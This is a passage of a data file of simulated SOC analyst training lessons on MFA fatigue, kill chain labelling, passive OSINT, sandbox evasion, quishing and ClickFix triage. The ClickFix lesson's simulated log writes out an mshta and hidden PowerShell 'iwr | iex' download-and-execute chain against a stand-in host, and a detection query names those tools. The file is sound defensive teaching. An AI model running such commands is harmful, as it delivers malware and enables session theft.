      'Weight EPSS (next-30-day probability) alongside actual asset exposure.',
      'Pair vulnerability alerts with SIEM/WAF checks to spot active exploitation attempts.',
      'Confirm compensating controls where emergency patching takes downtime.',
    ],
    baseline: 'Raw CVSS measures severity in isolation — risk-based triage prevents wasting patch windows on unreachable 9.8s.',
    pivotQuery: { dialect: 'SPL', label: 'Check edge logs for exploit probes', query: 'index=waf asset="Public Edge API" | stats count by signature, src_ip, action | sort -count' },
    trap: { myth: 'Always patch strictly from highest CVSS (10.0) downward.', reality: 'A public KEV vulnerability at CVSS 7.5 gets hit today while an air-gapped 9.8 waits harmlessly.' },
    takeaway: 'KEV + EPSS + Internet Exposure beats raw CVSS every single time.',
    tryView: { view: 'vulns', label: 'Open Vulnerabilities Queue' },
  },
  'l1-24': {
    title: 'Spotting help-desk vishing & MFA push-fatigue',
    format: 'log',
    source: 'IAM + Service Desk Audit (SIMULATED)',
    tier: 'L1',
    artifact: `18:10:02Z MFA_PUSH user=s.kumar status=denied src=198.51.100.33 (x9 in 4m)
18:14:19Z MFA_PUSH user=s.kumar status=approved src=198.51.100.33
18:15:02Z ENTRA    user=s.kumar event="Security info registered" method="Authenticator-iOS-NEW"`,
    spots: [
      { field: 'x9 in 4m -> approved', value: 'x9 in 4m', tone: 'signal', why: 'Classic MFA fatigue burst followed by an exhausted user tapping Approve.' },
      { field: 'Security info registered', value: 'Security info registered', tone: 'signal', why: 'Attacker immediately enrolled their OWN MFA device for durable persistence!' },
      { field: '198.51.100.33', value: '198.51.100.33', tone: 'pivot', why: 'Check IP across all sign-ins and verify caller identity with s.kumar out-of-band.' },
      { field: 'denied', value: 'denied', tone: 'context', why: 'Repeated denials prove the user initially resisted — treat with empathy, zero blame.' },
    ],
    steps: [
      'Thank the user without blame — fast reporting limits damage.',
      'Revoke ALL sessions and remove the newly registered MFA method immediately.',
      'Reset password AFTER revoking sessions and checking InboxRules / OAuth apps.',
      'Recommend number matching + FIDO2 phishing-resistant MFA to prevent repeats.',
    ],
    baseline: 'Legitimate MFA registrations happen during planned onboarding or verified IT help-desk tickets.',
    pivotQuery: { dialect: 'KQL', label: 'Catch new MFA device registrations after push bursts', query: 'AuditLogs | where OperationName has "User registered security info" | project TimeGenerated, InitiatedBy, TargetResources' },
    trap: { myth: 'Removing the attacker’s password access removes their newly enrolled MFA app.', reality: 'Remove rogue Authenticator/FIDO devices explicitly AND revoke refresh tokens.' },
    takeaway: 'Push storm → Approve → New MFA device = revoke sessions, delete rogue device, reset password, no blame.',
    tryView: { view: 'triage', label: 'Review Identity Alerts' },
  },
  'l1-15': {
    title: 'Classifying Cyber Kill Chain stages honestly',
    format: 'table',
    source: 'CRIMSON TOLL Worksheet (SIMULATED)',
    tier: 'L1',
    artifact: `STAGE           LABEL          EVIDENCE (UTC)
Delivery        Supported      02:14Z VPN logon valid creds (198.51.100.77)
Exploitation    Not applicable Credential-only access — no exploit involved
Installation    Supported      02:31Z Sysmon EID 13 Run key TollHelper
Exfiltration    Suspected      04:47Z 212MB archive %TEMP%\\freight-rates.7z; NO proxy capture!`,
    spots: [
      { field: 'Not applicable', value: 'Not applicable', tone: 'normal', why: 'Valid-credential access skipped software exploitation — NOT the same as "Not observed".' },
      { field: 'Suspected (no proxy capture)', value: 'NO proxy capture!', tone: 'signal', why: 'Staging is confirmed, egress is blind — claiming "exfil proved" or "clean" both lie!' },
      { field: 'Sysmon EID 13 Run key', value: 'Run key TollHelper', tone: 'signal', why: 'Direct persistence artifact supports Installation unambiguously.' },
      { field: '198.51.100.77', value: '198.51.100.77', tone: 'pivot', why: 'Pivot IP across firewall flow logs to compensate for missing proxy capture.' },
    ],
    steps: [
      'Pick exactly one label per stage: Supported, Suspected, Not observed, or Not applicable.',
      'Pair every label with its concrete UTC evidence.',
      'Remember "Not observed" = looked and saw nothing; "Not applicable" = stage does not belong.',
      'Never declare "zero exfiltration" over an unmonitored egress gap.',
    ],
    baseline: 'Honest investigations state both what telemetry proved AND what blind spots stayed unverified.',
    pivotQuery: { dialect: 'SPL', label: 'Check firewall egress volume to substitute missing proxy', query: 'index=firewall src="FRT-APP-02" earliest="03/14/2026:04:40:00" latest="03/14/2026:06:00:00" | stats sum(bytes_out) by dst_ip' },
    trap: { myth: 'Use "Not observed" and "Not applicable" interchangeably.', reality: 'Confusing them hides blind spots and tricks leadership into closing active data breaches.' },
    takeaway: 'Every stage label names its evidence — and "Not observed" is not "Not applicable".',
    tryView: { view: 'frameworks', label: 'Practice Kill Chain in Frameworks' },
  },
  'l1-25': {
    title: 'Safe OSINT pivoting without tipping off attackers',
    format: 'json',
    source: 'Passive Enrichment Log (SIMULATED)',
    tier: 'L1',
    artifact: `{
  "seed_domain": "cdn-update-meridian.example",
  "passive_steps": ["WHOIS history (reg 4d ago)", "Passive DNS -> 203.0.113.88", "CT Logs -> 3 sibling domains"],
  "unsafe_action_blocked": "Direct curl / browser visit from corp IP",
  "opsec_status": "PASSIVE ONLY"
}`,
    spots: [
      { field: 'CT Logs -> 3 sibling domains', value: '3 sibling domains', tone: 'pivot', why: 'Certificate Transparency finds related attacker domains passively without touching them.' },
      { field: 'reg 4d ago', value: 'reg 4d ago', tone: 'signal', why: 'Newly registered lookalike domain raises suspicion sharply.' },
      { field: 'Direct curl blocked', value: 'Direct curl / browser visit', tone: 'signal', why: 'Touching an attacker URL directly exposes corporate IP and triggers unique token burn/evasion.' },
      { field: 'PASSIVE ONLY', value: 'PASSIVE ONLY', tone: 'normal', why: 'Queries third-party cached records only — zero packets sent to attacker infra.' },
    ],
    steps: [
      'Start passive: WHOIS history, Passive DNS, CT logs, URL reputation caches.',
      'Pivot from domain → IP → TLS cert → sibling domains.',
      'NEVER click, curl, or resolve live canary URLs containing unique user query tokens.',
      'Record passive lookup date (UTC) and confidence inside the ticket.',
    ],
    baseline: 'Standard L1 enrichment stays 100% passive and cites cached third-party datasets.',
    pivotQuery: { dialect: 'SPL', label: 'Check internal hits to discovered sibling domains', query: 'index=dns query IN ("cdn-update-meridian.example","auth-meridian-cdn.example") | stats count by src_ip, query' },
    trap: { myth: 'Opening the suspicious link in Incognito mode keeps you safe.', reality: 'Incognito still sends your corp IP, browser fingerprint, and unique tracking URL straight to the attacker.' },
    takeaway: 'Enrich passively first (pDNS, WHOIS, CT logs) — never tip off or burn live phishing tokens.',
    tryView: { view: 'intel', label: 'Pivot in Threat Intel' },
  },
  'l1-26': {
    title: 'Reading a sandbox report critically (evasion tells)',
    format: 'json',
    source: 'Isolated Sandbox Summary · invoice.iso (SIMULATED)',
    tier: 'L1',
    artifact: `{
  "sha256": "9f82c1...d401",
  "verdict_score": "1/10 (Benign?)",
  "duration_sec": 45,
  "behaviors": ["cpuid hypervisor check", "Sleep(180000ms) skipped/timed out", "0 network calls"],
  "static_flags": ["High entropy .rsrc section", "Unusual PowerShell string"]
}`,
    spots: [
      { field: 'Sleep(180000ms)', value: 'Sleep(180000ms)', tone: 'signal', why: '3-minute sleep outlasts a 45-second sandbox run — classic sandbox evasion!' },
      { field: 'cpuid hypervisor check', value: 'cpuid hypervisor check', tone: 'signal', why: 'Sample checks if it is running inside a VM before dropping its real payload.' },
      { field: 'verdict_score 1/10', value: '1/10', tone: 'context', why: 'Low automated score reflects incomplete detonation, NOT proven benign safety.' },
      { field: 'High entropy .rsrc', value: 'High entropy .rsrc', tone: 'pivot', why: 'Indicates packed/encrypted payload — send SHA-256 to L2/Malware RE.' },
    ],
    steps: [
      'Never stop at the headline "1/10 Clean" badge — inspect behavior and static sections.',
      'Flag VM checks, mouse-move waits, and Sleep() calls exceeding run duration.',
      'Upload ONLY internal/approved private samples — never submit confidential files to public VT.',
      'Log SHA-256 + evasion tells clearly for L2.',
    ],
    baseline: 'Truly benign signed installers complete cleanly with expected metadata, valid EV certs, and zero VM-check sleeps.',
    pivotQuery: { dialect: 'KQL', label: 'Search fleet for matching SHA256 execution', query: 'DeviceFileEvents | where SHA256 startswith "9f82c1" | project Timestamp, DeviceName, FileName, FolderPath, InitiatingProcessFileName' },
    trap: { myth: '"Clean in sandbox" proves the attachment is safe to release.', reality: 'Evasive malware simply sleeps past the timer and fires silently on real employee laptops.' },
    takeaway: 'Clean sandbox = "no bad behavior seen during this run" — always check sleep/VM checks & OPSEC before uploading.',
    tryView: { view: 'mail', label: 'Inspect Malware Samples' },
  },
  'l1u-01': {
    title: 'Triaging quishing (QR-code) & AI-written lures',
    format: 'eml',
    source: 'SEG + Mobile Proxy Telemetry (SIMULATED)',
    tier: 'L1',
    artifact: `From: "HR Benefits" <hr-update@benefits-notice.example>
Subject: Mandatory 2027 MFA Renewal — scan QR on mobile
Attachment: mfa-qr-code.png (0 URLs extracted in plain-text body!)
Proxy (mobile BYOD): 2027-01-12T10:22Z GET https://m365-auth-qr.example/login -> POST credentials`,
    spots: [
      { field: '0 URLs extracted', value: '0 URLs extracted', tone: 'signal', why: 'Text-based email gateways miss URLs buried inside PNG/PDF QR codes.' },
      { field: 'mfa-qr-code.png', value: 'mfa-qr-code.png', tone: 'pivot', why: 'Decode the QR offline in CyberChef/sandbox — never scan with a personal phone!' },
      { field: 'mobile BYOD POST', value: 'm365-auth-qr.example', tone: 'signal', why: 'Scanning on an unmanaged phone hops past corporate desktop EDR.' },
      { field: 'HR Benefits', value: 'benefits-notice.example', tone: 'context', why: 'Polished AI-written prose has zero spelling mistakes — judge by domain & flow, not typos.' },
    ],
    steps: [
      'Spot the QR lure moving the victim from protected desktop → unmanaged mobile.',
      'Decode the PNG QR code safely using CyberChef / isolated decoder (never your phone!).',
      'Check Entra ID sign-in logs for subsequent logins from unfamiliar IPs.',
      'Purge matching emails across all mailboxes using the attachment hash.',
    ],
    baseline: 'Real MFA enrollments come directly from mysignins.microsoft.com without emailed QR attachments.',
    pivotQuery: { dialect: 'KQL', label: 'Sweep identical QR image hash across mailboxes', query: 'EmailAttachmentInfo | where FileName has "qr" and FileType == "png" | project Timestamp, RecipientEmailAddress, SenderFromAddress, SHA256' },
    trap: { myth: 'Well-written English with zero typos means it is legitimate.', reality: 'LLMs write flawless lures in every language — domain, authentication, and destination URL carry truth.' },
    takeaway: 'Quishing hides URLs from text filters and shifts victims to mobile — decode offline, never trust flawless grammar.',
    tryView: { view: 'mail', label: 'Inspect Quishing in Mail' },
  },
  'l1u-02': {
    title: 'ClickFix paste-and-run + stolen session token replay',
    format: 'cli',
    source: 'Defender XDR · DeviceProcessEvents (SIMULATED)',
    tier: 'L1',
    artifact: `2027-01-12T13:04:11Z proc=explorer.exe -> child=mshta.exe cmd="mshta https://verify-human.example/cf.hta"
2027-01-12T13:04:14Z proc=mshta.exe    -> child=powershell.exe cmd="powershell -W Hidden -c iwr https://verify-human.example/st.ps1 | iex"
2027-01-12T13:09:22Z Entra SigninLogs: user=t.brown status=0 (MFA satisfied by session cookie) ip=198.51.100.88 (new ASN)`,
    spots: [
      { field: 'explorer.exe -> mshta.exe', value: 'mshta.exe', tone: 'signal', why: 'Classic ClickFix fingerprint: victim pasted a fake CAPTCHA command into Win+R.' },
      { field: 'iwr | iex', value: 'iex', tone: 'signal', why: 'Download-and-execute in memory fetches the infostealer without email gateway visibility.' },
      { field: 'MFA satisfied by cookie', value: 'session cookie', tone: 'signal', why: 'Infostealer exfiltrated browser cookies — attacker replays a valid MFA session!' },
      { field: 'Entra SigninLogs status=0', value: 'status=0', tone: 'context', why: 'Cloud login succeeded smoothly with zero failed-password noise.' },
      { field: '198.51.100.88', value: '198.51.100.88', tone: 'pivot', why: 'Revoke t.brown sessions FIRST, isolate workstation, then reset password.' },
    ],
    steps: [
      'Recognize Win+R / explorer.exe → mshta/powershell/cmd manual paste chain.',
      'Correlate to Entra ID sign-in logs from an external ASN replaying a stolen session token.',
      'Containment order: 1) Revoke ALL sessions/tokens, 2) Isolate host, 3) Reset password, 4) Check persistence.',
      'Check if browser-saved passwords, SSH keys, or cloud CLI tokens also sat on disk.',
    ],
    baseline: 'Normal users never launch mshta.exe or remote PowerShell via Win+R from explorer.exe.',
    pivotQuery: { dialect: 'KQL', label: 'Hunt ClickFix explorer -> LOLBin chains', query: 'DeviceProcessEvents | where InitiatingProcessFileName =~ "explorer.exe" and FileName in~ ("mshta.exe","powershell.exe","cmd.exe") and ProcessCommandLine has_any ("http","iex","-enc")' },
    trap: { myth: 'MFA prevents infostealer account takeover.', reality: 'Session cookies stolen *after* MFA bypass the prompt — revoke active tokens immediately before resetting passwords.' },
    takeaway: 'ClickFix skips the email gateway via the clipboard; stolen cookies skip MFA — revoke tokens FIRST.',
    tryView: { view: 'triage', label: 'Practice Token Theft Triage' },
  },
}
